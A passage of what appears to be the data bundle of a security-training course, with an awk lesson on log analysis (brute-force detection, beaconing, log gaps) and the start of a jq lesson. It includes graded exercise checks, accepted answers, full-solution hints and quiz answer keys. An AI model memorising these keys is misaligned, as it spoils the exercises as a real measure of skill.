drawers with names",id:"s-arrays-drawers-with-names"},near:[{k:"cmd",re:"print c\\}'",fl:"",html:"<code>c</code> is the whole cupboard. Go through the drawers: <code>for (s in c) print s, c[s]</code>."},{k:"cmd",re:"^cut .*uniq",fl:"",html:"That works too. Now try it with an array, you will need it in the next tasks."}],hints:["The status is field 9. <code>c[$9]++</code> counts it.","In the <code>END</code> block: <code>for (s in c) print s, c[s]</code>.","<code>awk &#39;{c[$9]++} END {for (s in c) print s, c[s]}&#39; access.log</code> prints <strong>7</strong> lines, one for each code."],learnHtml:"An array keeps one counter for each value. awk opens a new drawer by itself when it meets a new code. At the end, a loop goes through all drawers and prints them.",answer:{v:"7"},titleHtml:"Count the lines of <code>access.log</code> per status code, with one awk program. How many different codes are there?"},{id:"bytes",title:"Add up the bytes per address in `access.log`. How many did 192.0.2.83 receive?",type:"answer_submitted",prompt:"Bytes",accept:["2024437"],see:{t:"Arrays: drawers with names",id:"s-arrays-drawers-with-names"},near:[{k:"cmd",re:"\\[\\$1\\]\\+\\+",fl:"",html:"That counts requests. To add up bytes, write <code>+= $10</code>."},{k:"ans",v:"172",html:"That is the number of requests. The question asks for bytes."}],hints:["Instead of <code>++</code>, add field 10.","<code>b[$1] += $10</code>. At the end, print the number and the address.","<code>awk &#39;{b[$1] += $10} END {for (a in b) print b[a], a}&#39; access.log | sort -rn</code> shows <strong>2024437</strong> for 192.0.2.83."],learnHtml:"<code>uniq -c</code> can only count lines. An array can also add up. So you see who used the most data, and not only who came most often. These are often two different addresses.",answer:{v:"2024437"},titleHtml:"Add up the bytes per address in <code>access.log</code>. How many did 192.0.2.83 receive?"},{id:"uniq",title:"Print every address of `access.log` only once, in the order of its first visit, to `~/visitors.txt`",detail:"Without `sort`.",type:"simulated_state",condition:"lines(/home/learner/visitors.txt, 37) && has(/home/learner/visitors.txt, /^192\\.0\\.2\\.45\\n192\\.0\\.2\\.63\\n198\\.51\\.100\\.23\\n192\\.0\\.2\\.34\\n/) && !sorted(/home/learner/visitors.txt)",see:{t:"The first time only",id:"s-the-first-time-only"},near:[{k:"if",cond:"sorted(/home/learner/visitors.txt)",html:"This list is sorted. The task wants the order of the first visit. Use <code>!seen[$1]++</code>."},{k:"if",cond:"has(/home/learner/visitors.txt, /GET/)",html:"These are whole lines. Add the action <code>{print $1}</code>."}],hints:["The condition is true only when the drawer is still empty.","<code>!seen[$1]++</code> is the condition, and <code>{print $1}</code> the action.","<code>awk &#39;!seen[$1]++ {print $1}&#39; access.log &gt; ~/visitors.txt</code>"],learnHtml:"This is one of the most famous awk programs. It keeps the order, so the first line of the result is the first visitor of the day. <code>sort -u</code> would lose that.",answer:{cmds:["awk '!seen[$1]++ {print $1}' access.log > ~/visitors.txt"]},titleHtml:"Print every address of <code>access.log</code> only once, in the order of its first visit, to <code>~/visitors.txt</code>",detailHtml:"Without <code>sort</code>."},{id:"names",title:"`hosts.txt` knows the names of our computers. Which name has the most lines in `fw.log`?",detail:"The source address is field 8, if you split at spaces and equals signs.",type:"answer_submitted",prompt:"Name",accept:["kiosk-3"],see:{t:"Two files",id:"s-two-files"},near:[{k:"cmd",re:"fw\\.log hosts\\.txt",fl:"",html:"The order matters. The file with the names comes first."},{k:"cmd",re:"NR ?== ?FNR (?!.*next)",fl:"",html:"Without <code>next</code>, the second part also runs for the lines of the first file."},{k:"ans",v:"10.20.4.112",html:"That is the address. Its name stands in hosts.txt."}],hints:["For the first file: <code>NR == FNR {n[$1] = $2; next}</code>.","For the second file: <code>$8 in n {c[n[$8]]++}</code>. At the end, print everything and sort it.","<code>awk -F&#39;[ =]+&#39; &#39;NR == FNR {n[$1] = $2; next} $8 in n {c[n[$8]]++} END {for (h in c) print c[h], h}&#39; hosts.txt fw.log | sort -rn</code> begins with <strong>kiosk-3</strong>."],learnHtml:"A log knows addresses, people know names. The first file fills the array, <code>next</code> skips the rest, and the second file uses it. With <code>-F&#39;[ =]+&#39;</code>, one or more spaces or equals signs count as one separator, so it fits both files.",answer:{v:"kiosk-3"},titleHtml:"<code>hosts.txt</code> knows the names of our computers. Which name has the most lines in <code>fw.log</code>?",detailHtml:"The source address is field 8, if you split at spaces and equals signs."},{id:"minute",title:"In `auth.log`, count the failed passwords per minute. Which minute has the most?",detail:"Date and time without seconds, for example `Nov 17 04:31`.",type:"answer_submitted",prompt:"Minute",accept:["Nov 18 02:14","02:14","18 Nov 02:14"],see:{t:"Cut a text apart",id:"s-cut-a-text-apart"},near:[{k:"cmd",re:"c\\[\\$3\\]\\+\\+",fl:"",html:"That counts per second. Use only the first five characters: <code>substr($3, 1, 5)</code>."},{k:"cmd",re:"c\\[substr",fl:"",html:"Now both days fall into the same drawer. Add the date in front: <code>$1 &quot; &quot; $2</code>."}],hints:["The time is field 3. <code>substr($3, 1, 5)</code> cuts off the seconds.","The name of the drawer: <code>$1 &quot; &quot; $2 &quot; &quot; substr($3, 1, 5)</code>.","<code>awk &#39;/Failed password/ {c[$1 &quot; &quot; $2 &quot; &quot; substr($3, 1, 5)]++} END {for (m in c) print c[m], m}&#39; auth.log | sort -rn | head</code> begins with <strong>Nov 18 02:14</strong>."],learnHtml:"One failure means nothing. Many failures within one minute are a program that tries passwords. To count per minute, build a name for the drawer from the date and the first five characters of the time.",answer:{v:"Nov 18 02:14"},titleHtml:"In <code>auth.log</code>, count the failed passwords per minute. Which minute has the most?",detailHtml:"Date and time without seconds, for example <code>Nov 17 04:31</code>."},{id:"field",title:"The address stands behind the word `from`, but not always in the same field. How many failed passwords came from 198.51.100.201?",type:"answer_submitted",prompt:"Number",accept:["100"],see:{t:"Cut a text apart",id:"s-cut-a-text-apart"},near:[{k:"cmd",re:"f\\[\\$1[13]\\]\\+\\+",fl:"",html:"This is right only for some of the lines. &quot;invalid user&quot; moves the address by two fields."},{k:"cmd",re:"\\$i\\+1",fl:"",html:"Brackets are missing: <code>$(i+1)</code>. Without them, awk adds 1 to the value of field i."}],hints:["<code>for (i = 1; i &lt; NF; i++)</code> goes through the fields.","<code>if ($i == &quot;from&quot;) f[$(i+1)]++</code> counts the field behind the word.","<code>awk &#39;/Failed password/ {for (i = 1; i &lt; NF; i++) if ($i == &quot;from&quot;) f[$(i+1)]++} END {for (a in f) print f[a], a}&#39; auth.log</code> shows <strong>100</strong> for 198.51.100.201."],learnHtml:"&quot;for root from&quot; and &quot;for invalid user admin from&quot; do not have the same number of words. So a fixed field number gives wrong results for half of the lines. The loop looks for the word <code>from</code> and takes the field behind it.",answer:{v:"100"},titleHtml:"The address stands behind the word <code>from</code>, but not always in the same field. How many failed passwords came from 198.51.100.201?"},{id:"guess",title:"Write the program `~/guess.awk`: it remembers the failures per address, and prints a line when an address with more than 10 failures gets in with a password. Run it on `auth.log`",detail:"`awk -f ~/guess.awk auth.log`",type:"simulated_state",condition:"exists(/home/learner/guess.awk) && said(/^\\s*g?awk .*-f \\S*guess\\.awk.*auth\\.log/, /^[^\\n]*198\\.51\\.100\\.201[^\\n]*\\n$/)",see:{t:"A program in a file",id:"s-a-program-in-a-file"},near:[{k:"if",cond:"has(/home/learner/guess.awk, /^\\s*'/)",html:"In a file, you do not need the single quotes. The shell does not see it."},{k:"if",cond:"has(/home/learner/guess.awk, /Accepted publickey/)",html:"Logins with a key are normal here. Look for <code>Accepted password</code>."},{k:"if",cond:"exists(/home/learner/guess.awk) && !tried(/awk .*-f/)",html:"The program is there. Run it: <code>awk -f ~/guess.awk auth.log</code>."},{k:"cmd",re:"^(\\.\\/|~\\/)guess\\.awk",fl:"",html:"awk has to run it: <code>awk -f ~/guess.awk auth.log</code>."}],hints:["Write it with <code>nano ~/guess.awk</code> or in the Text Editor. No single quotes around it.","Count the failures per address. For <code>Accepted password</code>, check whether there were more than 10.","Copy the program from the lesson into <code>~/guess.awk</code>. Then run <code>awk -f ~/guess.awk auth.log</code>."],learnHtml:"Now you build a real detection rule: many failures and then a success, from the same address. The program stands in the lesson. Try to understand each line, and change something to see what happens.",answer:{cmds:[`printf '%s\\n' '{ ip = ""; for (i = 1; i < NF; i++) if ($i == "from") ip = $(i+1) }' '/Failed password/   { fail[ip]++ }' '/Accepted password/ { if (fail[ip] > 10) print $1, $2, $3, $9, ip, fail[ip], "failures" }' > ~/guess.awk`,"awk -f ~/guess.awk auth.log"]},titleHtml:"Write the program <code>~/guess.awk</code>: it remembers the failures per address, and prints a line when an address with more than 10 failures gets in with a password. Run it on <code>auth.log</code>",detailHtml:"<code>awk -f ~/guess.awk auth.log</code>"},{id:"stay",title:"How long was martin logged in after that? Whole minutes",detail:"From `session opened` to `session closed`.",type:"answer_submitted",prompt:"Minutes",accept:["26","26 minutes","27"],see:{t:"Time",id:"s-time"},near:[{k:"cmd",re:"^grep martin auth\\.log$",fl:"",html:"Too many lines. Add <code>| grep session</code>."}],hints:["Search for the two lines: <code>grep martin auth.log | grep session</code>.","02:15:04 to 02:41:39. How many full minutes is that?","From 02:15:04 to 02:41:39 it is <strong>26</strong> minutes and 35 seconds."],learnHtml:"What could the intruder do in that time? To answer this, you need to know how long the session was open. Turn both times into seconds, or calculate in your head. For a script, only the first way works.",answer:{v:"26"},titleHtml:"How long was martin logged in after that? Whole minutes",detailHtml:"From <code>session opened</code> to <code>session closed</code>."},{id:"beat",title:"The kiosk calls 198.51.100.77 again and again. How many seconds lie between the first two calls?",detail:"`mktime` turns a time into seconds.",type:"answer_submitted",prompt:"Seconds",accept:["2700"],see:{t:"Rhythm and holes",id:"s-rhythm-and-holes"},near:[{k:"ans",v:"45",html:"These are the minutes. The question asks for seconds."},{k:"cmd",re:"mktime\\(\\$1\\)",fl:"",html:"<code>mktime</code> wants only spaces between the numbers. Replace <code>-</code>, <code>T</code>, <code>:</code> and <code>Z</code> first, with <code>gsub</code>."}],hints:["First look only at these lines: <code>grep &#39;dst=198.51.100.77&#39; fw.log | head</code>.","<code>t = $1; gsub(/[-TZ:]/, &quot; &quot;, t); s = mktime(t)</code> gives the seconds. Subtract the value of the line before.","<code>awk &#39;/dst=198.51.100.77/ {t = $1; gsub(/[-TZ:]/, &quot; &quot;, t); s = mktime(t); if (p) print s - p; p = s}&#39; fw.log | head</code> prints <strong>2700</strong> again and again: every 45 minutes."],learnHtml:"A person clicks irregularly. A program calls at fixed times. <code>mktime</code> turns the time of each line into seconds, and then you compare each call with the one before.",answer:{v:"2700"},titleHtml:"The kiosk calls 198.51.100.77 again and again. How many seconds lie between the first two calls?",detailHtml:"<code>mktime</code> turns a time into seconds."},{id:"gap",title:"The firewall normally writes at least one line in five minutes. Find the hole. From which time on are lines missing?",detail:"The time of the last line before the hole, `HH:MM:SS`.",type:"answer_submitted",prompt:"Time",accept:["03:09:17","2026-11-18T03:09:17Z"],see:{t:"Rhythm and holes",id:"s-rhythm-and-holes"},near:[{k:"ans",v:"03:43:33",html:"That is the first line after the hole. When did it begin?"},{k:"cmd",re:"\\/ 60 > 300",fl:"",html:"300 are already seconds, so do not divide."}],hints:["Use the program from the lesson. 5 minutes are 300 seconds.","It prints the last line before the hole, the first one after it, and the length.","The program from the lesson shows a hole of 2056 seconds. The last line before it was written at <strong>03:09:17</strong>."],learnHtml:"A log can lie by leaving something out. You compare each line with the one before, and print the place where more than 300 seconds are missing. Whoever stopped the firewall log at night did not want to be seen. Or was it only a restart? That is a question for the report.",answer:{v:"03:09:17"},titleHtml:"The firewall normally writes at least one line in five minutes. Find the hole. From which time on are lines missing?",detailHtml:"The time of the last line before the hole, <code>HH:MM:SS</code>."},{id:"chart",title:"Draw the night: write a bar chart of `access.log` to `~/chart.txt`, one line per hour of the day, with one `#` for every 10 requests",detail:"Each line begins with the hour in two digits, 24 lines in all.",type:"simulated_state",condition:"lines(/home/learner/chart.txt, 24) && has(/home/learner/chart.txt, /^00\\D.*\\n01\\D/) && has(/home/learner/chart.txt, /^02[^#]*#{15,16}\\s*$/m) && has(/home/learner/chart.txt, /^23\\D/m)",see:{t:"Pictures from text",id:"s-pictures-from-text"},near:[{k:"if",cond:"exists(/home/learner/chart.txt) && lines(/home/learner/chart.txt, 1)",html:"Everything is in one line. Add <code>print &quot;&quot;</code> after the signs, for the line end."},{k:"if",cond:"lines(/home/learner/chart.txt, 24) && has(/home/learner/chart.txt, /^0\\s/)",html:"Write the hour with two digits: <code>sprintf(&quot;%02d&quot;, i)</code>."},{k:"if",cond:"lines(/home/learner/chart.txt, 24) && !has(/home/learner/chart.txt, /#/)",html:"No signs. The drawers are called <code>02</code>, not <code>2</code>. Use the name from <code>sprintf</code> to look them up."}],hints:["The hour stands in field 4: <code>[18/Nov/2026:02:17:03</code>. <code>substr($4, 14, 2)</code> cuts it out.","In the <code>END</code> block: <code>for (i = 0; i &lt; 24; i++)</code>, make the name with <code>sprintf(&quot;%02d&quot;, i)</code>, and print a <code>#</code> for every 10.","<code>awk &#39;{c[substr($4, 14, 2)]++} END {for (i = 0; i &lt; 24; i++) {h = sprintf(&quot;%02d&quot;, i); printf &quot;%s &quot;, h; for (j = 0; j &lt; c[h] / 10; j++) printf &quot;#&quot;; print &quot;&quot;}}&#39; access.log &gt; ~/chart.txt</code>"],learnHtml:"A picture shows in one second what a table hides: normally, few people come at night, but one of the hours has a peak. You use a loop for the 24 hours and a second one for the signs.",answer:{cmds:[`awk '{c[substr($4, 14, 2)]++} END {for (i = 0; i < 24; i++) {h = sprintf("%02d", i); printf "%s ", h; for (j = 0; j < c[h] / 10; j++) printf "#"; print ""}}' access.log > ~/chart.txt`,"cat ~/chart.txt"]},titleHtml:"Draw the night: write a bar chart of <code>access.log</code> to <code>~/chart.txt</code>, one line per hour of the day, with one <code>#</code> for every 10 requests",detailHtml:"Each line begins with the hour in two digits, 24 lines in all."}],flags:[],quiz:[{id:"q1",prompt:"What does `c[$1]++` do?",options:["It jumps to the line whose number is in field 1","It adds 1 to field 1 and writes it back to the file","It counts each value of field 1 separately","It counts how many letters field 1 has"],correct:2,explanation:"`c` is an array. The value of field 1 is the name of the drawer, and in each drawer lies a number.",promptHtml:"What does <code>c[$1]++</code> do?",optionsHtml:["It jumps to the line whose number is in field 1","It adds 1 to field 1 and writes it back to the file","It counts each value of field 1 separately","It counts how many letters field 1 has"],explHtml:"<code>c</code> is an array. The value of field 1 is the name of the drawer, and in each drawer lies a number."},{id:"q2",prompt:"With two files, when is `NR == FNR` true?",options:["Always","Only if both files have the same length","Only for the last line","Only for the lines of the first file"],correct:3,explanation:"`NR` counts all lines, `FNR` starts again with each file. They are equal only in the first one.",promptHtml:"With two files, when is <code>NR == FNR</code> true?",optionsHtml:["Always","Only if both files have the same length","Only for the last line","Only for the lines of the first file"],explHtml:"<code>NR</code> counts all lines, <code>FNR</code> starts again with each file. They are equal only in the first one."},{id:"q3",prompt:"`for (k in c)` prints the values in which order?",options:["In no order that you can rely on","The biggest number first, then going down","Alphabetically, as in a dictionary","In the order of the file"],correct:0,explanation:"Send the result through `sort`. That is what it is for.",promptHtml:"<code>for (k in c)</code> prints the values in which order?",optionsHtml:["In no order that you can rely on","The biggest number first, then going down","Alphabetically, as in a dictionary","In the order of the file"],explHtml:"Send the result through <code>sort</code>. That is what it is for."},{id:"q4",prompt:"A machine contacts the same address every 45 minutes, day and night. What could that be?",options:["A person who likes the page","Nothing. The firewall counts one call many times","A broken cable that repeats the last packet","A program that asks for orders, a beacon"],correct:3,explanation:"People are irregular, programs are not. It can also be a harmless update service, so find out which program it is.",promptHtml:"A machine contacts the same address every 45 minutes, day and night. What could that be?",optionsHtml:["A person who likes the page","Nothing. The firewall counts one call many times","A broken cable that repeats the last packet","A program that asks for orders, a beacon"],explHtml:"People are irregular, programs are not. It can also be a harmless update service, so find out which program it is."},{id:"q5",prompt:"Half an hour is missing in a log. Which explanation is **not** possible?",options:["Logs have no holes, so awk is wrong","The service was stopped and started again","The disk was full, and nothing could be written","Somebody deleted lines from the file"],correct:0,explanation:"A hole is a finding of its own. Look for the reason: a restart, a full disk, or a person.",promptHtml:"Half an hour is missing in a log. Which explanation is <strong>not</strong> possible?",optionsHtml:["Logs have no holes, so awk is wrong","The service was stopped and started again","The disk was full, and nothing could be written","Somebody deleted lines from the file"],explHtml:"A hole is a finding of its own. Look for the reason: a restart, a full disk, or a person."}],groups:[{title:"Drawers with names",checks:["group","bytes","uniq"]},{title:"Two files, moving fields",checks:["names","minute","field"]},{title:"Events that belong together",checks:["guess","stay","beat","gap","chart"]}],walk:`<ol>
<li><code>awk &#39;{c[$9]++} END {for (s in c) print s, c[s]}&#39; access.log</code></li>
<li><code>awk &#39;{b[$1] += $10} END {for (a in b) print b[a], a}&#39; access.log | sort -rn</code></li>
<li><code>awk &#39;!seen[$1]++ {print $1}&#39; access.log &gt; ~/visitors.txt</code></li>
<li><code>awk -F&#39;[ =]+&#39; &#39;NR == FNR {n[$1] = $2; next} $8 in n {c[n[$8]]++} END {for (h in c) print c[h], h}&#39; hosts.txt fw.log | sort -rn</code></li>
<li><code>awk &#39;/Failed password/ {c[$1 &quot; &quot; $2 &quot; &quot; substr($3, 1, 5)]++} END {for (m in c) print c[m], m}&#39; auth.log | sort -rn</code></li>
<li>The loop for <code>from</code>, with <code>f[$(i+1)]++</code></li>
<li><code>~/guess.awk</code> from this lesson</li>
<li><code>grep martin auth.log | grep session</code>, and calculate</li>
<li><code>mktime</code> for the lines with 198.51.100.77</li>
<li>The program for holes</li>
<li>The chart</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to count and add up per address, per user, per minute</li>
<li>How to look something up in a second file</li>
<li>How to connect events that belong together</li>
<li>How to find the holes in a log</li>
</ul>
<h2 id="s-arrays-drawers-with-names">Arrays: drawers with names</h2>
<p>An <strong>array</strong> is a cupboard with many drawers. Each drawer has a name, and you can put a value into it. The name may be any text, for example an address:</p>
<pre><code>awk &#39;{c[$1]++} END {for (a in c) print c[a], a}&#39; access.log
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>c[$1]++</code></td>
<td>Go to the drawer with the name of field 1, and add 1</td>
</tr>
<tr>
<td><code>for (a in c)</code></td>
<td>For every drawer, put its name into <code>a</code></td>
</tr>
<tr>
<td><code>c[a]</code></td>
<td>What is in the drawer</td>
</tr>
</tbody></table></div>
<p>This does the work of <code>sort | uniq -c</code>, without sorting. And it can do more: <code>b[$1] += $10</code> adds up the bytes per address.</p>
<p><code>for (a in c)</code> gives the drawers in <strong>no useful order</strong>. Send the output through <code>sort -rn</code>.</p>
<p><code>if (x in c)</code> asks whether a drawer exists, without creating it. <code>delete c[x]</code> removes it.</p>
<h2 id="s-the-first-time-only">The first time only</h2>
<pre><code>awk &#39;!seen[$1]++ {print $1}&#39; access.log
</code></pre>
<p>The first time, the drawer is empty, which counts as false. <code>!</code> turns it into true, so the line is printed. After that, <code>++</code> has counted, and the condition is false. Unlike <code>sort -u</code>, this keeps the order of the file.</p>
<h2 id="s-two-files">Two files</h2>
<p>awk can read two files one after the other. <code>NR</code> counts all lines, <code>FNR</code> starts at 1 again for each file. So <code>NR == FNR</code> is true only for the first file.</p>
<pre><code>awk &#39;NR == FNR {name[$1] = $2; next}
     $1 in name {print name[$1], $0}&#39; hosts.txt other.log
</code></pre>
<p>The first line fills the cupboard with names. <code>next</code> jumps to the next line at once, so that the second part does not run. The second part then looks up the name. Neither file has to be sorted, as <code>join</code> would want.</p>
<h2 id="s-cut-a-text-apart">Cut a text apart</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Function</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>substr(s, 1, 5)</code></td>
<td>5 characters of <code>s</code>, from character 1 on</td>
</tr>
<tr>
<td><code>split(s, a, &quot;:&quot;)</code></td>
<td>Cut <code>s</code> at the colons into <code>a[1]</code>, <code>a[2]</code> ...</td>
</tr>
<tr>
<td><code>index(s, &quot;x&quot;)</code></td>
<td>The place of x in <code>s</code>, or 0</td>
</tr>
<tr>
<td><code>length(s)</code></td>
<td>The number of characters</td>
</tr>
<tr>
<td><code>gsub(/x/, &quot;y&quot;, s)</code></td>
<td>Replace every x in <code>s</code>. <code>sub</code> replaces only the first</td>
</tr>
<tr>
<td><code>sprintf(&quot;%02d&quot;, n)</code></td>
<td>Like printf, but gives back the text</td>
</tr>
<tr>
<td><code>tolower(s)</code>, <code>int(n)</code></td>
<td>Small letters, whole number</td>
</tr>
</tbody></table></div>
<p>In some logs, a value moves. In <code>auth.log</code>, the address stands behind the word <code>from</code>, but &quot;invalid user&quot; shifts it by two fields. A loop finds the word, wherever it is:</p>
<pre><code>for (i = 1; i &lt; NF; i++) if ($i == &quot;from&quot;) ip = $(i+1)
</code></pre>
<p><code>$(i+1)</code> is the field with the number i + 1.</p>
<h2 id="s-a-program-in-a-file">A program in a file</h2>
<p>A longer program belongs into its own file. Then you can comment it, keep it and share it. You run it with <code>awk -f guess.awk auth.log</code>. In the file there are no single quotes around it.</p>
<pre><code># many failures from one address, and then a login with a password
{ ip = &quot;&quot;; for (i = 1; i &lt; NF; i++) if ($i == &quot;from&quot;) ip = $(i+1) }

/Failed password/   { fail[ip]++ }
/Accepted password/ { if (fail[ip] &gt; 10) print $1, $2, $3, $9, ip, fail[ip], &quot;failures&quot; }
</code></pre>
<p>The program does not look at one line alone. It remembers what happened before. That is the idea behind most <strong>detection rules</strong> of a security platform: many failures, then a success, from the same source.</p>
<h2 id="s-time">Time</h2>
<p>Times such as 02:41:39 cannot be subtracted. Turn them into seconds first.</p>
<pre><code>split($3, t, &quot;:&quot;); s = t[1] * 3600 + t[2] * 60 + t[3]
</code></pre>
<p>This is enough if everything happens on one day. For a full date, GNU awk has <code>mktime</code>. It wants the text <code>YYYY MM DD HH MM SS</code>, and returns the seconds since 1970:</p>
<pre><code>t = $1; gsub(/[-TZ:]/, &quot; &quot;, t); s = mktime(t)
</code></pre>
<p>The other way is <code>strftime(&quot;%H:%M&quot;, s)</code>. Both exist in GNU awk and in newer versions of mawk.</p>
<h2 id="s-rhythm-and-holes">Rhythm and holes</h2>
<p>Keep the time of the line before in a variable, and compare:</p>
<pre><code>awk &#39;{t = $1; gsub(/[-TZ:]/, &quot; &quot;, t); s = mktime(t)
      if (p &amp;&amp; s - p &gt; 300) print last, $1, s - p
      p = s; last = $1}&#39; fw.log
</code></pre>
<p><code>p &amp;&amp;</code> makes sure that nothing is compared for the first line.</p>
<p>Two questions can be answered this way:</p>
<ul>
<li><strong>Is something too regular?</strong> Malware often asks its server for orders at fixed times. This is called <strong>beaconing</strong>. Update programs do it too, so it is a reason to look, not a proof.</li>
<li><strong>Is something missing?</strong> A log that always has a line every few minutes should not be silent for half an hour. Somebody may have stopped the service or deleted lines. Write it into your report, even if you do not know the reason.</li>
</ul>
<h2 id="s-pictures-from-text">Pictures from text</h2>
<p>A loop prints one sign for every ten requests:</p>
<pre><code>for (j = 0; j &lt; c[h] / 10; j++) printf &quot;#&quot;
</code></pre>
<p>Such a chart needs no program and no permission, and it shows at once when something was different.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/gawk/manual/html_node/Arrays.html" target="_blank" rel="noopener noreferrer">The GNU awk user&#39;s guide: arrays</a></li>
<li><a href="https://attack.mitre.org/techniques/T1110/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: brute force, password guessing</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"09-jq-first",title:"jq, read JSON",summary:"Cloud services and modern tools write JSON. Find your way through it, pick what you need, repair a broken file, and spot a service account that works at night.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["json","jq","cloud","logs"],objectives:["Read objects and arrays","Write a path to any value","Filter with select","Find the error in a broken file"],standards:{mitre_attack:["T1078.004","T1136.003","T1087.004"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["jq1"],json:"inventory.json",apps:["terminal","jsontree","editor","files","guide"],open:["jsontree","terminal"],banner:!1,notify:{title:"From: Paige",body:"~/inventory.json is the list of our servers, ~/cloud.json the audit log of our cloud account. Something in the log worries me. Learn to read JSON first, then look.",icon:"report"}},checks:[{id:"pretty",title:"`inventory.json` is one endless line. Print it in a form that people can read",type:"simulated_state",condition:'said(/\\bjq\\b/, /^\\{\\n {2}"generated"[\\s\\S]*\\n {2}"servers": \\[/)',see:{t:"A path to every value",id:"s-a-path-to-every-value"},near:[{k:"cmd",re:"^cat inventory",fl:"",html:"Everything in one line. Let jq print it: <code>jq . inventory.json</code>."},{k:"cmd",re:"^jq inventory\\.json",fl:"",html:"jq takes the first word as the filter. Put a dot before the name of the file."},{k:"cmd",re:"^jq -c",fl:"",html:"<code>-c</code> does the opposite: everything in one line. Leave it out."}],hints:["The filter for &quot;everything&quot; is one single character.","It is a dot, with a space before the name of the file.","<code>jq . inventory.json</code>"],learnHtml:"Programs do not care about line breaks, so they leave them out. A dot is the filter that changes nothing, and jq prints the result with one entry per line. This is what you do first with every JSON file.",answer:{cmds:["jq . inventory.json"]},titleHtml:"<code>inventory.json</code> is one endless line. Print it in a form that people can read"},{id:"path",title:"Open the **JSON Explorer**. Find the server `db01`, and click on its used disk space, `used_gb`",detail:"Above the tree, you see the path to the value.",type:"simulated_state",condition:"jt-path == .servers[3].disk.used_gb",see:{t:"A path to every value",id:"s-a-path-to-every-value"},near:[{k:"if",cond:"jt-path ~ /size_gb/",html:"That is the size of the disk. Click on <code>used_gb</code>, one line lower."},{k:"if",cond:"jt-path ~ /^\\.servers\\[[0-24-9]\\]\\.disk\\.used_gb/",html:"This belongs to another server. db01 is number 3."}],hints:["Open the JSON Explorer on the desktop. Click on <code>servers</code>, then look into the entries.","db01 is number 3. Click on <code>3</code>, then on <code>disk</code>, then on <code>used_gb</code>.","Above the tree it now says <code>.servers[3].disk.used_gb</code>. The button <strong>Use as filter</strong> runs it."],learnHtml:"To write a filter, you need the path to the value. In the JSON Explorer, you open the boxes one by one, and it writes the path for you. Notice the number in it: arrays count from 0, so <code>[3]</code> is the fourth server.",answer:{steps:["Above the tree it now says <code>.servers[3].disk.used_gb</code>.","The button <strong>Use as filter</strong> runs it."]},titleHtml:"Open the <strong>JSON Explorer</strong>. Find the server <code>db01</code>, and click on its used disk space, <code>used_gb</code>",detailHtml:"Above the tree, you see the path to the value."},{id:"len",title:"How many servers does the list have? Let jq count them",type:"answer_submitted",prompt:"Number",accept:["6","six"],see:{t:"A pipe inside of jq",id:"s-a-pipe-inside-of-jq"},near:[{k:"cmd",re:"^jq length|^jq '\\.? ?\\|? ?length'",fl:"",html:"That counts the keys of the whole object. Go into <code>.servers</code> first."},{k:"cmd",re:"^jq \\.servers \\| length",fl:"",html:"Without quotes, the shell looks for a program called length. Put the filter in single quotes."}],hints:["Which word gives the number of entries?","<code>.servers | length</code>, in single quotes.","<code>jq &#39;.servers | length&#39; inventory.json</code> prints <strong>6</strong>."],learnHtml:"Do not count by hand. <code>.servers</code> is the array, and <code>length</code> tells you how many entries it has. The pipe between them stands inside of the quotes, because it belongs to jq and not to the shell.",answer:{v:"6"},titleHtml:"How many servers does the list have? Let jq count them"},{id:"names",title:"Write the names of all servers to `~/servers.txt`, one per line and without quotes",type:"simulated_state",condition:"has(/home/learner/servers.txt, /^files01\\nweb01\\napp01\\ndb01\\nbackup01\\nkiosk-3\\n$/)",see:{t:"Output",id:"s-output"},near:[{k:"if",cond:'has(/home/learner/servers.txt, /"/)',html:"The names still have quotes. Add <code>-r</code>."},{k:"cmd",re:"\\.servers\\.name",fl:"",html:"<code>servers</code> is a list, and a list has no name. Go through all entries, with <code>[]</code>."}],hints:["<code>.servers[]</code> gives every server. What comes behind it?","<code>.servers[].name</code>, and the option for raw text.","<code>jq -r &#39;.servers[].name&#39; inventory.json &gt; ~/servers.txt</code>"],learnHtml:"<code>[]</code> without a number means &quot;every entry&quot;. The names come out one by one. For a list that other tools can read, you do not want the quotes, so use <code>-r</code>.",answer:{cmds:["jq -r '.servers[].name' inventory.json > ~/servers.txt"]},titleHtml:"Write the names of all servers to <code>~/servers.txt</code>, one per line and without quotes"},{id:"port",title:"Which server has port 5900 open? That is a remote control for the screen",type:"answer_submitted",prompt:"Server",accept:["kiosk-3"],see:{t:"Choose with select",id:"s-choose-with-select"},near:[{k:"cmd",re:'index\\("5900"\\)',fl:"",html:"In this file, ports are numbers. Leave out the quotes."},{k:"cmd",re:"\\.ports == 5900",fl:"",html:"<code>.ports</code> is a whole list, not one number. Look inside of it, with <code>index(5900)</code>."}],hints:["Go through all servers, and choose with <code>select( )</code>.","The test is <code>.ports | index(5900)</code>. The number has no quotes.","<code>jq -r &#39;.servers[] | select(.ports | index(5900)) | .name&#39; inventory.json</code> prints <strong>kiosk-3</strong>."],learnHtml:"<code>select</code> lets only some servers through. <code>.ports</code> is an array, and <code>index(5900)</code> looks for the number in it. A kiosk in the lobby with an open remote control is not a good idea.",answer:{v:"kiosk-3"},titleHtml:"Which server has port 5900 open? That is a remote control for the screen"},{id:"tags",title:"How many servers have the tag `customer-data`?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Choose with select",id:"s-choose-with-select"},near:[{k:"cmd",re:"index\\(customer-data\\)",fl:"",html:"Without quotes, jq looks for a function called customer. Write <code>&quot;customer-data&quot;</code>."}],hints:["The same as with the ports, only with a text.","A text needs double quotes: <code>index(&quot;customer-data&quot;)</code>.","<code>jq -r &#39;.servers[] | select(.tags | index(&quot;customer-data&quot;)) | .name&#39; inventory.json</code> prints <strong>2</strong> names."],learnHtml:"Tags are labels that people put on servers. If they are right, they answer the most important question after an incident within a second: where are the data of our customers?",answer:{v:"2"},titleHtml:"How many servers have the tag <code>customer-data</code>?"},{id:"hosts",title:"Write a list to `~/hosts.txt`: address, a space, name. 